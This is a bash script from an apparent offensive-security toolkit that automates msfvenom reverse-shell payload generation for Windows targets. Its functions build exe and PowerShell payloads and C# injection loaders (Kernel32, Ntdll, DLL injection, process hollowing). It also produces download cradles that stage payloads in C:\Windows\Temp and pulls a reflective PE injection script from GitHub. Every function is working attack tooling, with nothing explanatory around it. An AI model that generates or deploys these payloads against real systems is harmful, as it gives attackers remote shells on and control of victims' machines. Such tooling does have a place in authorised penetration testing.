#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")

prepare_msfvenom() {
    if [[ -z $host_port ]]; then
        host_port=4444  # Default reverse shell port
    fi
    if [[ -z $host_ip ]]; then
        host_ip=$(get_host_ip)
    fi
    if [[ -z $payload_type ]]; then
        payload_type="windows/x64/shell_reverse_tcp"
    fi 
}

get_meterpreter_reverse_shell() {
    prepare_msfvenom
    if [[ -z $payload_format ]]; then
        payload_format="exe"
    fi
    if [[ -z $payload_output ]]; then
        payload_output="payload.exe"
    fi
    if [[ -z $target_arch ]]; then
        target_arch="x64"
    fi
    local cmd="msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f $payload_format -o $payload_output"
    echo "$cmd"
    eval "$cmd"
    if [[ $payload_format == "exe" ]]; then
        generate_windows_download "$payload_output" "C:\\Windows\\Temp\\$payload_output"
    fi
}

get_ps1_reverse_shell() {
    prepare_msfvenom
    if [[ -z $payload_output ]]; then
        payload_output="shell.txt"
    fi
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f ps1 -o $payload_output >> $trail_log
    local payload=$(cat $payload_output)
    cp $SCRIPTDIR/../ps1/msfvenom_runner.ps1 .
    payload=$(escape_sed "$payload")
    sed -i -E 's/\{payload\}/'"$payload"'/g' msfvenom_runner.ps1    
    generate_iwr_cradle "msfvenom_runner.ps1"
}

get_msfrunner_reverse_shell() {
    prepare_msfvenom
    if [[ -z $payload_output ]]; then
        payload_output="shellcode.txt"
    fi
    if [[ -z $target_arch ]]; then
        target_arch="x64"
    fi
    if [[ -z $InjectionMethod ]]; then
        InjectionMethod="Kernel32"
    fi
    if [[ -z $target_src_dir ]]; then
        target_src_dir="Injection"
    fi
    msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f csharp -o $payload_output >> $trail_log
    if [[ -d $target_src_dir ]]; then
        rm -rf $target_src_dir
    fi
    cp -rf $SCRIPTDIR/../cs/Injection .
    mv Injection $target_src_dir
    mv $target_src_dir/Injection.csproj $target_src_dir/$target_src_dir.csproj
    local payload=$(cat $payload_output)
    payload=$(escape_sed "$payload")
    cp $SCRIPTDIR/../c/run_windows_dll_shellcode.c .
    sed -i -E 's/\{payload\}/'"$payload"'/g' $target_src_dir/ProgramNtdll.cs
    sed -i -E 's/\{payload\}/'"$payload"'/g' $target_src_dir/ProgramKernel32.cs
    if [[ $InjectionMethod == "Kernel32" ]]; then
        sed -i -E 's/\{InjectionMethod\}/Kernel32/g' $target_src_dir/Program.cs
    elif [[ $InjectionMethod == "Ntdll" ]]; then
        sed -i -E 's/\{InjectionMethod\}/Ntdll/g' $target_src_dir/Program.cs
    elif [[ $InjectionMethod == "DllInjection" ]]; then
        msfvenom -p $payload_type LHOST=$host_ip LPORT=$host_port -f dll -o $target_src_dir.dll >> $trail_log
        sed -i -E 's/\{InjectionMethod\}/DllInjection/g' $target_src_dir/Program.cs
        sed -i -E "s/\{payload_name\}/$target_src_dir.dll/g" $target_src_dir/ProgramDllInjection.cs
        sed -i -E "s/\{http_ip\}/$http_ip/g" $target_src_dir/ProgramDllInjection.cs
        sed -i -E "s/\{http_port\}/$http_port/g" $target_src_dir/ProgramDllInjection.cs
    elif [[ $InjectionMethod == "ProcessHollow" ]]; then
        sed -i -E 's/\{InjectionMethod\}/ProcessHollow/g' $target_src_dir/Program.cs
        sed -i -E "s/\{payload\}/$payload/g" $target_src_dir/ProgramProcessHollow.cs
    else
        echo "Invalid InjectionMethod: $InjectionMethod. Valid options are: Kernel32, Ntdll, DllInjection, ProcessHollow"
        return 1
    fi
    build_dotnet "$target_src_dir"
    if [[ -f $target_zip_file ]]; then
        unzip -o $target_zip_file
    fi
    if [[ -f $target_build_dir/$target_src_dir.exe ]]; then
        generate_windows_download "$target_build_dir\\$target_src_dir.exe" "C:\\Windows\\Temp\\$target_src_dir.exe"
    fi
    echo "c:\\Windows\\Temp\\$target_src_dir.exe"
}


get_reverse_shell_reflective_pe_injection() {
    local url="https://raw.githubusercontent.com/charnim/Invoke-ReflectivePEInjection.ps1/refs/heads/main/Invoke-ReflectivePEInjection.ps1"
    if [[ ! -f Invoke-ReflectivePEInjection.ps1 ]]; then
        wget -q -O Invoke-ReflectivePEInjection.ps1 $url
    fi
    cp $SCRIPTDIR/../ps1/reflective_dll_injection.ps1 .
    if [[ -z $payload_file ]]; then
        echo "Payload file not provided. Please set the payload_file variable before calling get_reverse_shell_reflective_pe_injection."
        return 1
    fi
    sed -i -E "s/\{http_ip\}/$http_ip/g" reflective_dll_injection.ps1
    sed -i -E "s/\{http_port\}/$http_port/g" reflective_dll_injection.ps1
    sed -i -E "s/\{payload_file\}/$payload_file/g" reflective_dll_injection.ps1
    cmd=$(generate_iwr_cradle "reflective_dll_injection.ps1")
    echo "$cmd"
    encode_powershell "$cmd"
    
}